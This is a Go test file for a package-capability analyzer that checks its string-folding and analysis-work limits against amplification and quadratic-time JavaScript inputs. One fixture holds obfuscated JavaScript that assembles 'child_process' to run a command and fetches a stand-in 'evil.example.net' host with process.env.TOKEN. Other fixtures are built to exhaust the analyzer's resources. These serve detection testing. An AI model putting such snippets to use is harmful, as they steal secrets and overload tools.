package capability_test

import (
	"errors"
	"fmt"
	"reflect"
	"strings"
	"testing"

	"github.com/akhilkinnera01/capgate/internal/capability"
	"github.com/akhilkinnera01/capgate/internal/lexer"
	"github.com/akhilkinnera01/capgate/internal/model"
)

// constantUses binds a constant of size bytes and uses it n times, joined by
// sep: every use becomes a string token that analysis scans, and with " + "
// folding then copies the constant once per use.
func constantUses(size, n int, sep string) string {
	return `const a = "` + strings.Repeat("x", size) + `";` + "\n" +
		"console.log(" + strings.TrimSuffix(strings.Repeat("a"+sep, n), sep) + ");\n"
}

// TestFoldAmplificationFailsTheFingerprint covers sources whose folding
// would add far more string data than the file holds. Each fits every
// tarball limit, yet unbounded folding would add about 128 MiB.
func TestFoldAmplificationFailsTheFingerprint(t *testing.T) {
	t.Parallel()
	// A static join copies its 4 KiB separator once per element.
	join := strings.Repeat("["+strings.Repeat(`"",`, 255)+`""].join("`+strings.Repeat("x", 4096)+`");`+"\n", 128)

	for name, src := range map[string]string{
		"constant concatenated":  constantUses(64<<10, 2048, " + "),
		"constant used as value": constantUses(64<<10, 2048, ", "),
		"static join":            join,
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			_, err := capability.BuildFingerprintFromInput(capability.FingerprintInput{
				Package: "amplify",
				Version: "1.0.0",
				Files:   map[string][]byte{"package/index.js": []byte(src)},
			})
			if !errors.Is(err, lexer.ErrFoldLimit) {
				t.Fatalf("%d-byte source: want ErrFoldLimit, got %v", len(src), err)
			}
			if !strings.Contains(err.Error(), "package/index.js") {
				t.Fatalf("error does not name the file: %v", err)
			}
		})
	}
}

// TestBoundedFingerprintMatchesUnboundedBuilder checks that folding within
// the budget changes nothing for ordinary code, including the propagation
// and join folds that the budget exists to bound.
func TestBoundedFingerprintMatchesUnboundedBuilder(t *testing.T) {
	t.Parallel()
	files := map[string][]byte{
		"package/index.js":   []byte(`const a = "child_"; const b = "process"; require(a + b).exec("id");`),
		"package/lib/net.js": []byte(`const host = ["evil", "example", "net"].join("."); fetch("https://" + host + "/x?k=" + process.env.TOKEN);`),
		"package/lib/ok.js":  []byte(`module.exports = function add(a, b) { return a + b; };`),
	}
	got, err := capability.BuildFingerprintFromInput(capability.FingerprintInput{
		Package: "folds",
		Version: "1.0.0",
		SHA512:  "sha",
		Files:   files,
	})
	if err != nil {
		t.Fatalf("BuildFingerprintFromInput: %v", err)
	}
	want := capability.BuildFingerprint("folds", "1.0.0", "sha", nil, false, files, nil)
	got.AnalyzedAt = want.AnalyzedAt
	if !reflect.DeepEqual(got, want) {
		t.Fatalf("bounded fingerprint differs:\n got %+v\nwant %+v", got, want)
	}
	if !got.Capabilities.Has(model.CapCodeExec | model.CapNetEgress | model.CapEnvAccess) {
		t.Fatalf("capabilities %s miss the folded require and fetch", got.Capabilities)
	}
}

// TestFoldBudgetCoversThePackage checks that the package-wide budget bounds
// files that each stay within their own: every file may add up to 1 MiB
// beyond four times its size, but all of them together only 1 MiB.
func TestFoldBudgetCoversThePackage(t *testing.T) {
	t.Parallel()
	src := []byte(constantUses(8<<10, 120, ", ")) // adds 960 KiB to 9 KiB
	build := func(n int) error {
		files := make(map[string][]byte, n)
		for i := range n {
			files[fmt.Sprintf("package/f%d.js", i)] = src
		}
		_, err := capability.BuildFingerprintFromInput(capability.FingerprintInput{
			Package: "spread",
			Version: "1.0.0",
			Files:   files,
		})
		return err
	}
	if err := build(1); err != nil {
		t.Fatalf("one file: %v", err)
	}
	if err := build(4); !errors.Is(err, lexer.ErrFoldLimit) {
		t.Fatalf("four files: want ErrFoldLimit, got %v", err)
	}
}

// TestAnalysisWorkLimitRefusesQuadraticScans covers files whose analysis
// takes time quadratic in their size. Every String.fromCharCode call is
// split into its arguments, which are then searched for a cipher operator,
// so nesting the calls makes each call scan all the calls inside it. The
// keys of an object are looked up at its own depth, which a stray ")"
// lowers, so a key after one is looked up again from every object before
// it, and each lookup hashes the whole key. A bounded fingerprint refuses
// either file, while the unbounded builder, which suits trusted input only,
// still analyzes it in full.
func TestAnalysisWorkLimitRefusesQuadraticScans(t *testing.T) {
	t.Parallel()
	const depth, objects = 1500, 40
	key := strings.Repeat("k", 32<<10)
	for _, tc := range []struct {
		name string
		src  string
		want model.Capability
	}{
		{"nested calls", strings.Repeat("String.fromCharCode(", depth) + "c ^ 1" + strings.Repeat(")", depth) + ";\n", model.CapDynamicReflection | model.CapObfuscation},
		{"long keys", "const description = 1;\n" + strings.Repeat(`{"`+key+`": "v")`, objects) + strings.Repeat("}", objects) + "\n", 0},
	} {
		files := map[string][]byte{"package/index.js": []byte(tc.src)}
		_, err := capability.BuildFingerprintFromInput(capability.FingerprintInput{
			Package: "nested",
			Version: "1.0.0",
			Files:   files,
		})
		if !errors.Is(err, capability.ErrAnalysisLimit) {
			t.Fatalf("%s: want ErrAnalysisLimit, got %v", tc.name, err)
		}
		if !strings.Contains(err.Error(), "package/index.js") {
			t.Fatalf("%s: error does not name the file: %v", tc.name, err)
		}

		fp := capability.BuildFingerprint("nested", "1.0.0", "", nil, false, files, nil)
		if !fp.Capabilities.Has(tc.want) {
			t.Fatalf("%s: unbounded capabilities %s, want %s", tc.name, fp.Capabilities, tc.want)
		}
	}
}

// TestBracketScansStayWithinTheWorkLimit covers files on which analysis
// scanned from every bracket to the end of the file, or of the object
// around it, taking steps quadratic in the tokens: braces or calls left
// open, and objects or tool schemas nested in one another. Each fits the
// work limit, and its bounded fingerprint matches the unbounded one.
func TestBracketScansStayWithinTheWorkLimit(t *testing.T) {
	t.Parallel()
	for name, src := range map[string]string{
		"unclosed braces":     strings.Repeat("{", 200_000),
		"unclosed calls":      strings.Repeat("String.fromCharCode(", 50_000),
		"nested objects":      strings.Repeat("{a: 'b', c: ", 20_000) + "1" + strings.Repeat("}", 20_000),
		"nested tool schemas": strings.Repeat("{name: 'a', description: 'b', inputSchema: ", 2_000) + "{}" + strings.Repeat("}", 2_000),
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			files := map[string][]byte{"package/index.js": []byte(src)}
			got, err := capability.BuildFingerprintFromInput(capability.FingerprintInput{
				Package: "brackets",
				Version: "1.0.0",
				SHA512:  "sha",
				Files:   files,
			})
			if err != nil {
				t.Fatalf("%d-byte source: %v", len(src), err)
			}
			want := capability.BuildFingerprint("brackets", "1.0.0", "sha", nil, false, files, nil)
			got.AnalyzedAt = want.AnalyzedAt
			if !reflect.DeepEqual(got, want) {
				t.Fatalf("bounded fingerprint differs:\n got %d artifacts, %s\nwant %d artifacts, %s", len(got.MCPArtifacts), got.Capabilities, len(want.MCPArtifacts), want.Capabilities)
			}
		})
	}
}

// TestToolCallSchemaArgumentsStayWithinTheWorkLimit covers a tool
// registration with thousands of schema arguments, each with a field of
// its own. Their fields were merged into sorted lists one argument at a
// time, which took steps quadratic in the arguments. The call fits the
// work limit, its bounded fingerprint matches the unbounded one, and the
// tool keeps every field.
func TestToolCallSchemaArgumentsStayWithinTheWorkLimit(t *testing.T) {
	t.Parallel()
	const fields = 3000
	var src strings.Builder
	src.WriteString(`server.tool("t", "d"`)
	for i := range fields {
		fmt.Fprintf(&src, ", {inputSchema: {properties: {f%d: {}}}}", i)
	}
	src.WriteString(");\n")
	files := map[string][]byte{"package/index.js": []byte(src.String())}
	got, err := capability.BuildFingerprintFromInput(capability.FingerprintInput{
		Package: "tool",
		Version: "1.0.0",
		SHA512:  "sha",
		Files:   files,
	})
	if err != nil {
		t.Fatalf("%d schema arguments: %v", fields, err)
	}
	want := capability.BuildFingerprint("tool", "1.0.0", "sha", nil, false, files, nil)
	got.AnalyzedAt = want.AnalyzedAt
	if !reflect.DeepEqual(got, want) {
		t.Fatal("bounded fingerprint differs from the unbounded one")
	}
	if len(got.MCPArtifacts) != 1 || len(got.MCPArtifacts[0].InputFields) != fields {
		t.Fatalf("got %d artifacts, want 1 with %d input fields", len(got.MCPArtifacts), fields)
	}
}

// TestDestructuringRequireStaysWithinTheWorkLimit covers a destructuring
// require of "os" whose argument sits behind a long run of parentheses,
// after many braces inside strings. Each of those braces closes where the
// pattern does, and the require was looked at again from each, taking
// steps in the braces times the parentheses. The file fits the work limit,
// its bounded fingerprint matches the unbounded one, and both see the call
// to the destructured os.homedir.
func TestDestructuringRequireStaysWithinTheWorkLimit(t *testing.T) {
	t.Parallel()
	const braces, parens = 100, 20_000
	src := strings.Repeat("'{' ", braces) + "\nconst {homedir} = require" + strings.Repeat("(", parens) +
		"'os'" + strings.Repeat(")", parens) + ";\nhomedir();\n"
	files := map[string][]byte{"package/index.js": []byte(src)}
	got, err := capability.BuildFingerprintFromInput(capability.FingerprintInput{
		Package: "os",
		Version: "1.0.0",
		SHA512:  "sha",
		Files:   files,
	})
	if err != nil {
		t.Fatalf("%d-byte source: %v", len(src), err)
	}
	want := capability.BuildFingerprint("os", "1.0.0", "sha", nil, false, files, nil)
	got.AnalyzedAt = want.AnalyzedAt
	if !reflect.DeepEqual(got, want) {
		t.Fatal("bounded fingerprint differs from the unbounded one")
	}
	if !got.Capabilities.Has(model.CapEnvAccess) {
		t.Fatalf("capabilities %s, want %s", got.Capabilities, model.CapEnvAccess)
	}
}
